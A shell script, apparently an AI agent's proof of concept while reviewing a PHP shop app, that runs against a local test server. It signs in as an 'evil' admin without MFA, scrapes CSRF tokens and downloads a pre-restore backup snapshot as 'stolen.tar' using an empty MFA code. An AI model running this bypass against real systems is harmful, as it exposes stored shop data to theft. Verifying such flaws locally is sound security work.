#!/bin/sh
# step 4 of mfa_bypass_restore.sh alone (evil already restored): sign in as evil, download the pre-restore snapshot.
W=/tmp/claude-0/-home-user-BareBonesEshop/0d748840-4251-5787-841e-a11f82aad9b2/scratchpad/r73/secA; P=18500; B=http://127.0.0.1:$P/admin.php
csrf() { curl -s -c $1 -b $1 "$B?p=${2:-backups}" | grep -o 'name="csrf_token" value="[^"]*"' | head -1 | sed 's/.*value="//;s/"//'; }
rows() { curl -s -b $1 "$B?p=backups" | tr -d '\n' | grep -o 'data-backup="[^"]*">.\{0,400\}</tr>' | sed 's/data-backup="\([^"]*\)".*<\/label><\/td><td>\([^<]*\)<.*/\1|\2/'; }
# 4. sign in as evil (no MFA), download the pre-restore snapshot with evil's password and no code
E=$W/out/evil.jar; rm -f $E; T=$(csrf $E dashboard)
curl -s -c $E -b $E -o /dev/null -w "evil sign-in %{http_code} %{redirect_url}\n" --data-urlencode "csrf_token=$T" --data-urlencode admin_login=1 --data-urlencode admin_username=evil --data-urlencode admin_password=Evil-owner-password-1 $B
rows $E
SNAP=$(rows $E | grep -i 'snapshot\|before a restore\|pre-restore' | head -1 | cut -d'|' -f1)
echo "snapshot: $SNAP"
T=$(csrf $E); curl -s -b $E -c $E -o $W/out/stolen.tar -w "download snapshot as evil: %{http_code} %{content_type} %{size_download} bytes\n" --data-urlencode "csrf_token=$T" --data-urlencode "path=$SNAP" --data-urlencode current_password=Evil-owner-password-1 --data-urlencode current_mfa= "$B?p=backups&action=download"
tar tf $W/out/stolen.tar 2>/dev/null
